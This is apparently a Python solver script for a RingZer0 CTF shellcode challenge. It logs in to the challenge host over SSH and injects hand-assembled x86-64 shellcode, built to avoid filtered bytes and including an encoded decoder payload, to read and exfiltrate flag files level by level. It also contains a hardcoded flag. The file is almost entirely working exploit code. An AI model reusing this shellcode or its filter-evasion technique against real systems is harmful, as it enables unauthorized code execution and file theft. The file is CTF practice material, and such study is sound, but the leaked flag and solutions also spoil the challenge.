#!/usr/bin/env python3
import re
import subprocess
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10127
NONCE = "VERIFY-L4-1783010000"
FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")
BAD = {
    2: bytes.fromhex("0a0d2f2e6299"),
    3: bytes.fromhex("0a0d2f2e624898993031"),
    4: bytes.fromhex("0a0d2e2fff0f0548"),
}


def asm_bytes(source):
    return subprocess.check_output(
        [
            "python3",
            "-c",
            "from pwn import *; import sys; context.arch='amd64'; sys.stdout.buffer.write(asm(sys.stdin.read()))",
        ],
        input=source.encode(),
    )


def check(level, blob):
    bad = BAD.get(level, b"")
    hits = sorted(set(blob) & set(bad))
    print(f"[*] level{level} len={len(blob)} bad_hits={[hex(x) for x in hits]}")
    return not hits


def payload_level2():
    sc = asm_bytes(
        """
        xor rax, rax
        xor rdi, rdi
        mov rsi, rsp
        push 25
        pop rdx
        syscall
        xor rax, rax
        inc rax
        inc rax
        xchg rdi, rsi
        syscall
        xchg rax, rsi
        xchg rdi, rsi
        push 127
        pop rdx
        syscall
        xor rax, rax
        inc rax
        mov rdi, rax
        syscall
        """
    )
    assert check(2, sc)
    assert len(sc) <= 50
    return sc, b"/home/level2/level2.flag\x00\n"


def payload_level2_single_stage():
    # Builds "level2.flag\0" on stack as "level2Xflag\0", then flips X to ".".
    sc = asm_bytes(
        """
        xor eax, eax
        push rax
        mov rbx, 0x0067616c6658326c
        push rbx
        pushw 0x6576
        pushw 0x656c
        xor byte ptr [rsp+6], 0x76
        mov rdi, rsp
        xor esi, esi
        mov al, 2
        syscall
        xchg esi, eax
        mov al, 40
        push 1
        pop rdi
        push -1
        pop r10
        syscall
        """
    )
    assert check(2, sc)
    assert len(sc) <= 50
    return sc


def payload_level3():
    sc = asm_bytes(
        """
        push 1
        pop rbx
        dec bl
        push rbx
        pop rax
        push rbx
        pop rdi
        push rsp
        pop rsi
        push 25
        pop rdx
        syscall
        push rbx
        pop rax
        inc al
        inc al
        push rdi
        push rsi
        pop rdi
        pop rsi
        syscall
        push rax
        push rsi
        push rdi
        pop rsi
        pop rax
        pop rdi
        push 127
        pop rdx
        syscall
        push rbx
        pop rax
        inc al
        push rax
        pop rdi
        syscall
        """
    )
    assert check(3, sc)
    assert len(sc) <= 50
    return sc, b"/home/level3/level3.flag\x00\n"


def payload_level4():
    # Original RingZer0 level-4 decoder payload, with encoded `push 25`
    # (`6a 19`, encoded as `6b 1a`) instead of encoded `push 18`.
    sc = bytes.fromhex(
        "4c8d358b5634124981ee785634126a2b5941fe0e4983c601e2f7"
        "6b015c54595460555f6b1a5b1006545935035857605f10065157585f59606b805b10065459350251601006c4"
    )
    assert check(4, sc)
    assert len(sc) <= 80
    return sc, b"/home/level4/level4.flag\x00\n"


def payload_getcwd():
    sc = asm_bytes(
        """
        mov rdi, rsp
        xor esi, esi
        mov sil, 0xff
        push 79
        pop rax
        syscall
        mov rsi, rsp
        push 1
        pop rdi
        xor eax, eax
        mov al, 1
        xor edx, edx
        mov dl, 0xff
        syscall
        """
    )
    assert check(2, sc)
    assert len(sc) <= 50
    return sc


def payload_open_read_write(path):
    parts = []
    b = path.encode() + b"\x00"
    while b:
        chunk, b = b[-8:], b[:-8]
        parts.append(int.from_bytes(chunk.ljust(8, b"\x00"), "little"))
    pushes = "\n".join(f"mov rbx, 0x{val:016x}; push rbx" for val in parts)
    return asm_bytes(
        f"""
        xor eax, eax
        push rax
        {pushes}
        mov rdi, rsp
        xor esi, esi
        cdq
        push 2
        pop rax
        syscall
        mov rdi, rax
        mov rsi, rsp
        xor edx, edx
        mov dh, 4
        xor eax, eax
        syscall
        mov rdx, rax
        push 1
        pop rdi
        xor eax, eax
        mov al, 1
        syscall
        """
    )


def run_shellcode(user, password, shellcode, post_send=b""):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        PORT,
        user,
        password,
        look_for_keys=False,
        allow_agent=False,
        timeout=8,
        banner_timeout=8,
        auth_timeout=8,
    )
    chan = client.invoke_shell(width=120, height=40)
    chan.settimeout(0.0)
    buf = b""
    deadline = time.time() + 8
    while time.time() < deadline and b"shellcode>" not in buf:
        if chan.recv_ready():
            buf += chan.recv(4096)
        else:
            time.sleep(0.05)
    if b"shellcode>" not in buf:
        client.close()
        raise RuntimeError(f"no shellcode prompt for {user}: {buf!r}")
    print(buf.decode("latin-1", errors="replace"))
    escaped = b"".join(f"\\x{x:02x}".encode() for x in shellcode)
    chan.send(escaped + b"\n")
    if post_send:
        time.sleep(0.25)
        chan.send(post_send + b"\n")
    out = b""
    deadline = time.time() + 7
    while time.time() < deadline:
        if chan.recv_ready():
            out += chan.recv(4096)
        elif chan.exit_status_ready():
            break
        else:
            time.sleep(0.05)
    client.close()
    return buf + out


def extract_flag(label, out):
    print(out.decode("latin-1", errors="replace"))
    m = FLAG_RE.search(out)
    if not m:
        raise RuntimeError(f"no flag in {label}")
    flag = m.group(0).decode()
    print(f"[+] {label}: {flag}")
    return flag


def main():
    print(f"NONCE={NONCE}")
    level1 = "FLAG-1Ql864uTj8pY2470t85VX42q1B"
    print("[*] level2 cwd diagnostic")
    print(run_shellcode("level2", level1, payload_getcwd()).decode("latin-1", errors="replace"))
    level2_stage1, level2_stage2 = payload_level2()
    level2 = extract_flag("level2", run_shellcode("level2", level1, level2_stage1, level2_stage2))
    level3_payload, level3_path = payload_level3()
    print(f"[*] level3 len={len(level3_payload)}")
    level3 = extract_flag("level3", run_shellcode("level3", level2, level3_payload, level3_path))
    payload, level4_path = payload_level4()
    print(f"[*] level4 len={len(payload)}")
    out = run_shellcode("level4", level3, payload, level4_path)
    flag = extract_flag("level4", out)
    print(f"LEVEL2_FLAG={level2}")
    print(f"LEVEL3_FLAG={level3}")
    print(f"LEVEL4_FLAG={flag}")


if __name__ == "__main__":
    main()
